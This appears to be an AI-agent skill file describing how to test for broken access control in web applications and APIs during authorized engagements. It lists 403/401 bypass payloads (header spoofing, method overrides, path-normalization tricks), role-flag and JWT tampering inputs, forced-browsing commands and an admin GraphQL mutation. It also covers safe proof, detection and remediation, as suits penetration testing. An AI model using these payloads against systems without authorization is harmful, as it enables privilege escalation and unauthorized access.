---
name: godmode-access-control
description: "Broken access control for authorized web and API testing (OWASP A01, the #1 risk): vertical and horizontal privilege escalation, forced browsing to unlinked/admin resources, missing function-level authorization, role/path/method-based bypasses, and client-side-only controls. Covers URL and parameter tampering, HTTP method and header override bypasses (X-Original-URL, X-Forwarded-For, X-HTTP-Method-Override), reverse-proxy/app path-normalization desync (Traefik/Caddy/nginx CVEs), referer/role-flag trust, multi-step flow and state bypasses, and JWT/role-claim tampering overlap. Companion arsenal.md (403/401 bypass + escalation payloads) and bypasses.md. Complements godmode-idor (object-level). Load when testing authorization boundaries, admin panels, role separation, or multi-tenant function access."
version: "1.1.0"
last_verified: "2026-12-25"
category: web
surface: "Web application / API"
severity: high
difficulty: intermediate
triggers:
  - "broken access control"
  - "privilege escalation"
  - "forced browsing"
  - "missing function level authorization"
  - "admin panel bypass"
  - "authorization bypass"
  - "vertical privilege escalation"
  - "role bypass"
  - "owasp a01"
tags:
  - access-control
  - authorization
  - privilege-escalation
  - web
  - owasp-top-10
mitre:
  - T1190
  - T1068
  - T1548
cwe:
  - CWE-284
  - CWE-285
  - CWE-862
  - CWE-863
  - CWE-425
owasp:
  - "A01:2021"
  - "A01:2025"
  - "WSTG-ATHZ-02"
capec:
  - CAPEC-122
tools:
  - burp-suite
  - autorize
  - authmatrix
  - ffuf
  - feroxbuster
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-idor
  - godmode-sqli
  - godmode-prototype-pollution
  - godmode-api-security
authorization: required
sources:
  - title: "OWASP Top 10 — A01:2021 Broken Access Control"
    url: "https://owasp.org/Top10/A01_2021-Broken_Access_Control/"
    kind: standard
  - title: "OWASP Top 10 (2025) — A01:2025 Broken Access Control"
    url: "https://owasp.org/Top10/2025/A01_2025-Broken_Access_Control/"
    date: "2025"
    kind: standard
  - title: "PortSwigger Web Security Academy — Access control vulnerabilities"
    url: "https://portswigger.net/web-security/access-control"
    kind: docs
  - title: "OWASP WSTG — Testing for Bypassing Authorization Schema (WSTG-ATHZ-02)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/05-Authorization_Testing/02-Testing_for_Bypassing_Authorization_Schema"
    kind: standard
  - title: "OWASP Cheat Sheet — Authorization"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html"
    kind: standard
  - title: "PortSwigger — Autorize / authorization testing"
    url: "https://github.com/PortSwigger/autorize"
    kind: tool
  - title: "PayloadsAllTheThings — Account & Authorization bypass"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Account%20Takeover"
    kind: research
  - title: "HackTricks — Access control / 403 & 401 bypass"
    url: "https://book.hacktricks.xyz/pentesting-web/403-and-401-bypasses"
    kind: research
  - title: "Traefik security advisory GHSA-gm3x-23wp-hc2c (CVE-2025-66490) — path-normalization matcher bypass"
    url: "https://github.com/traefik/traefik/security/advisories/GHSA-gm3x-23wp-hc2c"
    date: "2025"
    kind: advisory
  - title: "Praetorian — Reverse-proxy header-smuggling / normalization auth bypasses (Fabio, OAuth2-proxy)"
    url: "https://www.praetorian.com/blog/"
    date: "2025"
    kind: research
  - title: "Joshua Rogers — nginx proxy_pass URL decoding/normalization is dangerous"
    url: "https://joshua.hu/proxy-pass-nginx-decoding-normalizing-url-path-dangerous"
    date: "2025"
    kind: research
  - title: "nomore403 — 40X bypass automation (verb/header/path/encoding)"
    url: "https://github.com/devploit/nomore403"
    kind: tool
---

# Broken Access Control — Offensive Testing Methodology

Access control decides *who can do what*. When it's enforced in the UI but not the server, scoped by role but not by resource, or checked on one route but not its siblings, an authenticated user reaches functions and data they shouldn't. OWASP ranks Broken Access Control the #1 web risk (A01) — in their data essentially every tested app had some form of it. This skill covers the **function/role/path** slice (vertical and horizontal escalation, forced browsing, missing function-level auth, 403/401 bypasses); the **object-level** slice (per-record ownership) lives in `godmode-idor`. In practice you test them together.

> **Authorization:** You will attempt to reach admin functions and other roles' capabilities — stay strictly in scope, use program-provided accounts, perform the minimum action that proves the gap, and avoid state-changing admin operations on production without explicit approval. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Build a role/endpoint matrix** — enumerate every function per role (anon, user, support, admin) by crawling each account separately.
2. **Diff the roles** — anything a high role can do that a low role shouldn't is a candidate; replay high-role requests with low-role sessions.
3. **Forced-browse** the gaps — hit admin/hidden endpoints directly as a low/anon user; the UI hiding them is not a control.
4. **Bypass guards** — method/header/path/role-flag tricks against any 403/401.
5. **Escalate** — flip role flags, tamper JWT/role claims, abuse registration/password-reset/approval flows.
6. **Prove safely** with a read-only or reversible action, screenshot role vs access, write up.

---

## Reconnaissance & Surface Mapping — Build the Matrix

```text
# For each role, capture the full set of reachable functions:
anon   -> public pages, login, register, password reset, API docs
user   -> their dashboard, settings, actions
support-> partial admin
admin  -> user management, config, impersonation, export, audit
# Sources of hidden endpoints:
- JS bundles / source maps (admin routes, feature flags, API paths)
- robots.txt, sitemap, swagger/openapi, GraphQL introspection
- old API versions (/v1 vs /v2), mobile endpoints, internal hostnames
- directory/endpoint fuzzing: ffuf/feroxbuster on /admin, /internal, /api/*
- parameter names hinting at roles: role=, is_admin=, debug=, impersonate=
```

Crawl the app **once per account** and save each session's sitemap — the diff between a high-role and low-role crawl is your attack list. Autorize automates the replay; the matrix tells you what to look for.

---

## Detection & Triage

```text
Take a high-privilege request, replay with a lower-privilege (or no) session →
  ├─ 200 + action performed            → broken access control CONFIRMED (vertical)
  ├─ 200 + partial (read works, write 403) → function-level gap on read only; note scope
  ├─ 302 to login / 401                 → auth required (try forced browse variants / token tamper)
  ├─ 403                                 → authz present → run the 403-bypass tree below
  └─ 404                                 → may be "authz-denied" in disguise → vary method/path/version
```

### Role/permission matrix with Autorize & AuthMatrix

```text
# Autorize: set the LOW-priv (or unauthenticated) token as the test identity; browse as a HIGH-priv
#   user; review every request flagged "Bypassed!" — those are endpoints the low role reached.
# AuthMatrix: define roles (columns) x requests (rows), run once, get a full allow/deny grid.
#   Best when there are >2 roles — it surfaces exactly which role reaches which function.
```

---

## Exploitation

### Vertical privilege escalation (reach higher-role functions)

```http
# Forced browsing: low/anon user hits an admin function directly
GET /admin/users HTTP/1.1                 Cookie: session=<low-priv>
POST /admin/users/1024/promote HTTP/1.1   Cookie: session=<low-priv>
# Role parameter trust (server believes a client-supplied role)
POST /api/users {"email":"x","role":"admin"}
PATCH /api/users/self {"isAdmin":true}
# Registration/approval flow gaps — self-register then self-approve, or skip an approval step
```

### Horizontal + cross-role function access

```text
# Same-level users reaching each other's functions, or a "support" role using admin-only actions.
# Combine with godmode-idor: function reachable AND object not owned = full compromise.
```

### 403 / 401 bypass tree

```text
# HTTP method
GET /admin -> 403  ->  POST /admin   PUT /admin   PATCH   HEAD   OPTIONS   TRACE   arbitrary verb
# Method-override headers (gateway honors them)
X-HTTP-Method-Override: GET     X-Method-Override: GET     X-HTTP-Method: GET
# URL/path normalization & traversal-to-bypass (front-end allows, back-end routes differently)
/admin   ->  /Admin  /ADMIN  /admin/  /admin/.  /admin/..;/admin  /%2e/admin  /admin%20  /admin..;/
/admin   ->  /./admin   /admin//   /admin%2f   /admin#   /admin?   /;/admin   /admin.json
# Source/forwarding header trust (app thinks request is internal/from localhost/admin host)
X-Original-URL: /admin      X-Rewrite-URL: /admin
X-Forwarded-For: 127.0.0.1  X-Forwarded-Host: internal  X-Real-IP: 127.0.0.1
X-Custom-IP-Authorization: 127.0.0.1    Client-IP: 127.0.0.1    Host: localhost
# Referer-based "admin" checks
Referer: https://target/admin
# Path confusion between proxy and app (classic access-control break)
/public/..%2fadmin     /static/..;/admin     double-encoding %252e%252e
```

The mechanism: the component enforcing authz and the component routing the request disagree about what the path/method/source *is*. Walk the tree and watch for any 200 or behavior change.

### Role-claim / token tampering (overlap with auth)

```text
# JWT: alg:none, weak HMAC secret (crack with hashcat), kid injection, or editable role claim
{"sub":"user","role":"admin"}  -> re-sign if secret known / downgrade alg -> replay
# Opaque/role cookies: flip role=user -> role=admin, group ids, tenant ids
# GraphQL: call admin-only mutations directly (introspection reveals them); per-field authz often missing
mutation { deleteUser(id:"1002"){ ok } }
```

Deep auth-token work (JWT algorithm confusion, OAuth, SAML) belongs in the dedicated auth skills; here, test whether a *tampered role* actually grants function access.

### Multi-step flow & state bypasses

```text
# Skip a step: go straight to step 3's endpoint without completing step 1-2 (e.g. checkout, KYC, MFA enroll)
# Replay a privileged intermediate token/state to a lower-priv account
# Force-browse the "success"/"confirm" endpoint of a flow you shouldn't finish
# Mass-assignment during an allowed update to set a field a higher role controls (role, balance, verified)
```

### Forced-browsing automation

```bash
# Discover hidden/admin functions, then test each as low-priv
feroxbuster -u https://target -w routes.txt -C 404 -x json
ffuf -u https://target/FUZZ -w admin-wordlist.txt -mc 200,201,204,301,302,403 -H "Cookie: session=<low>"
# 403s are interesting — they exist but block you -> feed into the bypass tree
```

---

## Payload Arsenal

The curated 403/401 and escalation sets below cover the common path; the **exhaustive matrix** (every method/header/path-mutation permutation, per-proxy normalization tricks, role-flag and JWT escalation payloads, and the matching `nomore403`/`ffuf` automation) is in [`arsenal.md`](arsenal.md). Each entry is tied to the control it defeats.

### 403 / 401 bypass — the high-yield subset (apply against any guard)

```http
# method + override
POST /admin        PUT /admin        PATCH /admin        TRACE /admin       <arbitrary> /admin
X-HTTP-Method-Override: GET      X-Method-Override: GET      X-HTTP-Method: GET
# source-trust headers (app thinks the request is internal/localhost/admin-host)
X-Original-URL: /admin           X-Rewrite-URL: /admin
X-Forwarded-For: 127.0.0.1       X-Real-IP: 127.0.0.1       Client-IP: 127.0.0.1
X-Forwarded-Host: localhost      X-Custom-IP-Authorization: 127.0.0.1       Host: localhost
Referer: https://target/admin
# path normalization desync (front-end ACL matches literal, app routes normalized)
/admin/   /admin/.   /admin//   /./admin   /admin%20   /admin%09   /admin?   /admin#
/admin..;/   /admin;/   /%2e/admin   /admin%2f   /ADMIN   /Admin   /admin.json   /admin;.css
/%61dmin   /adm%69n   (encode one letter)   //admin   /./admin/./
# encoded-char matcher bypass (Traefik CVE-2025-66490 class: %2f %5c %00 %3b %3f %23)
/prefix%2f..%2fadmin   /documents%5c..%5cadmin   /app%23/admin   /app%3f/admin
# double / overlong encoding
/%252e%252e/admin      /%c0%af admin
```

### Role-flag / mass-assignment escalation

```text
POST /api/users              {"email":"x","role":"admin"}        {"roles":["admin"]}
PATCH /api/users/self        {"isAdmin":true}  {"is_staff":true}  {"admin":1}  {"verified":true}
hidden fields to try: role roles isAdmin is_admin is_staff group groupId permissions
                      tenantId orgId accountType plan verified approved balance credit
```

### Token / claim tamper (test whether a *tampered role* grants function access)

```text
JWT: alg:none ; {"role":"admin"} re-signed with cracked HMAC ; kid/jku/x5u injection
Opaque cookie: role=user->admin ; group/tenant id swap ; base64 role blob flip
GraphQL: call admin-only mutations directly (introspection lists them)
```

---

## Current Techniques & Recent CVEs

Broken access control is mostly per-app logic, but 2025–2026 brought a wave of **reverse-proxy ↔ application path-normalization** CVEs — the enforcing tier and the routing tier disagree about the path. Verify any CVE/version against the vendor advisory before citing.

| Date | Technique / fact | Applies to | Notes / Source |
|---|---|---|---|
| 2021 / 2025 | **A01 is #1** — OWASP found broken access control in essentially all tested apps; maps to CWE-284/862/863/425 | all web/APIs | OWASP Top 10 A01:2021 and 2025 edition |
| 2025 | **Traefik path-normalization matcher bypass (CVE-2025-66490)** — requests with encoded restricted chars (`%2f %5c %00 %3b %3f %23`) slip past `Path`/`PathPrefix`/`PathRegex` matchers, reaching routes/ACLs they shouldn't | Traefik < 2.11.32 and 2.11.31–3.6.2 | GHSA-gm3x-23wp-hc2c — upgrade; mirrors the classic proxy↔app desync |
| 2025 | **Caddy reverse-proxy ACL bypass (GHSA-4xrr-hq4w-6vf4)** — `/do%5ccuments/` (encoded backslash) bypasses a `/documents/*` restriction when the upstream uses `try_files`; outcome depends on `route` ordering | Caddy reverse-proxy configs | encoded-separator normalization differential |
| 2025 | **nginx `proxy_pass` decode/normalize differential** — in common configs nginx decodes+normalizes the proxied path, creating a front/back path disagreement an ACL can't see | nginx reverse proxies | Joshua Rogers research; also "off-by-slash" source-code leak class |
| 2025 | **Reverse-proxy header-smuggling auth bypass** — hop-by-hop header stripping + underscore↔hyphen header normalization defeat forward-auth (Fabio CVE-2025-48865, OAuth2-proxy CVE-2025-64484) | sidecar/forward-auth proxies | Praetorian — same proxy-trust class as Apache CVE-2022-31813 |
| ongoing | **403/401 bypass via path & header confusion** — `X-Original-URL`, `X-Forwarded-For: 127.0.0.1`, `/..;/`, normalization gaps between proxy and app | apps behind reverse proxies/API gateways | PortSwigger / HackTricks 403-bypass |
| ongoing | **Missing function-level auth** — admin mutations/endpoints reachable by direct request; UI-only hiding | REST/GraphQL | OWASP; GraphQL introspection reveals admin ops |
| ongoing | **Role-flag / mass-assignment escalation** — `role=admin`/`isAdmin=true` accepted on create/update | apps trusting client role fields | pair with `godmode-idor` mass-assignment |
| ongoing | **Flow/state skipping** — jumping past approval/MFA/payment steps by calling later endpoints directly | multi-step business flows | business-logic testing |

---

## WAF / Filter / Defense Bypass

```text
# The access-control bypass set IS largely the 403/401 tree — apply it whenever a guard fires:
- method swap + method-override headers
- path normalization: case, trailing /, /./, /..;/, %2e, %2f, double-encoding, ;params, .json/.;
- source-trust headers: X-Forwarded-For/Host, X-Original-URL, X-Rewrite-URL, Client-IP, Host: localhost
- protocol/version: HTTP/1.0 vs 2, /v1 vs /v2, http vs https vhost
- content-type flip (json<->form<->xml) if authz keys off one parser
```

Always vary one dimension at a time so you learn which inconsistency the bypass exploits — that detail is the remediation. The **full bypass playbook** — the complete 403/401 permutation matrix, per-proxy normalization CVE payloads (Traefik/Caddy/nginx encoded-separator tricks), flow-state and token-tamper escalation, and `nomore403`/`ffuf` automation — is in [`bypasses.md`](bypasses.md).

---

## Proving Impact (Safe PoC)

- **Read gap:** retrieve an admin-only page/record as a low/anon user; screenshot the response alongside the role you used. Prefer non-sensitive admin views (a settings label, a count) over dumping user data.
- **Write/privileged action:** demonstrate with the smallest reversible action (promote a *test* account you control, toggle a benign setting) and revert it; do not perform destructive or customer-affecting admin operations. Where production write is risky, prove reachability with a dry-run/validation response (e.g. a 200/precondition on the admin endpoint) and state the impact.
- **Escalation:** show the before/after role (e.g. `role:user` → function succeeds that requires `admin`). Screenshot the tampered request and the privileged result.
- Capture the exact request and the role/session used so the authorization gap is reproducible and the fix is obvious.

## Detection / Defender View

- **In logs:** low-privilege sessions requesting admin/internal paths; 403/404 bursts followed by a 200 (bypass success); requests carrying `X-Original-URL`/`X-Rewrite-URL`/`X-Forwarded-For: 127.0.0.1`/method-override headers; unusual HTTP methods on sensitive routes; role fields in create/update bodies; direct hits to multi-step endpoints out of order.
- **Signatures/queries:** alert when a request's authenticated role ≠ the route's required role; detect path-normalization anomalies at the app layer (not just the proxy); flag JWTs with `alg:none` or role changes; monitor admin endpoints for non-admin principals.
- **Hunt:** accounts touching functions above their role; forced-browsing patterns (sequential admin-path probing); privilege changes not initiated by an admin; proxy/app routing mismatches (same path, different outcome).

## Remediation

- **Deny by default**; grant access explicitly per function and per record. Enforce every check **server-side** — the UI/client is never a control.
- **Centralise authorization** (middleware/policy engine, e.g. RBAC/ABAC) invoked on every route and mutation; don't scatter ad-hoc `if role==` checks that drift.
- **Never trust client-supplied role/identity** (role fields, headers, cookies); derive the principal from the authenticated session/token and the required permission from the server-side route config.
- **Normalise then authorize**: canonicalise the path/method before the access check so the enforcing layer and the routing layer agree (kills `/..;/`, case, encoding bypasses); ignore `X-Original-URL`/override headers unless explicitly trusted.
- **Apply the same checks everywhere**: all API versions, content types, methods, and GraphQL fields/mutations; disable introspection in prod or authorize it.
- **Guard flows and mass assignment**: enforce step order and re-check state server-side; allow-list writable fields; re-verify role on privileged mutations.
- **Log and alert** on access-control denials and anomalies; test authorization in CI with role-matrix tests.

## Engagement Cheatsheet

```bash
# 1. crawl per role (anon/user/support/admin); save each sitemap
# 2. diff roles -> list of high-role functions; replay them with low/anon sessions (Autorize/AuthMatrix)
# 3. forced-browse hidden/admin routes (feroxbuster/ffuf) as low-priv; 403s -> bypass tree
# 4. 403 bypass: method swap, X-Original-URL / X-Forwarded-For:127.0.0.1, /..;/ , %2e, trailing /, .json
# 5. role tamper: role=admin / isAdmin=true on create/update; JWT role claim; call admin GraphQL mutations
# 6. flow skip: hit later-step endpoints directly; mass-assign privileged fields
# 7. prove with read/reversible action, screenshot role vs access, write up with the exact gap
```

## Pitfalls & OPSEC

- **404 can mean "denied."** Don't conclude an endpoint is safe from a single 404 — vary method, path shape, and version first.
- **403 bypasses are inconsistency bugs** — a trick that works on one route may not on another; test per-endpoint and record which inconsistency applied.
- **Admin actions are dangerous** — promoting/deleting/exporting affects real users; use test accounts, reversible actions, and get approval for production writes.
- **Separate the slices** — a reachable admin *function* on an object you don't own needs `godmode-idor` too; don't conflate function-level and object-level findings.
- **Client-side "role" rendering fools you** — the menu hiding a button is not access control; always test the server endpoint directly.
- **Noise** — forced browsing and 403 fuzzing generate many requests and alerts; throttle, scope wordlists, and prefer targeted replay from the role matrix.
- **Token tampering scope** — cracking/forging tokens may exceed a bug-bounty's rules; confirm it's permitted before attacking the signing key.

## Key References

- CWE-284 (Improper Access Control), CWE-285, CWE-862 (Missing Authorization), CWE-863, CWE-425 (Forced Browsing); OWASP A01:2021 & A01:2025; WSTG-ATHZ-02; CAPEC-122; ATT&CK T1190, T1068, T1548.
- OWASP Top 10 — A01 Broken Access Control (2021 & 2025) — https://owasp.org/Top10/A01_2021-Broken_Access_Control/ , https://owasp.org/Top10/2025/A01_2025-Broken_Access_Control/
- PortSwigger Web Security Academy — Access control vulnerabilities — https://portswigger.net/web-security/access-control
- OWASP WSTG — Bypassing Authorization Schema (ATHZ-02) — https://owasp.org/www-project-web-security-testing-guide/ ; OWASP Authorization Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html
- Autorize — https://github.com/PortSwigger/autorize ; PayloadsAllTheThings — https://github.com/swisskyrepo/PayloadsAllTheThings ; HackTricks — 403/401 bypasses — https://book.hacktricks.xyz/pentesting-web/403-and-401-bypasses
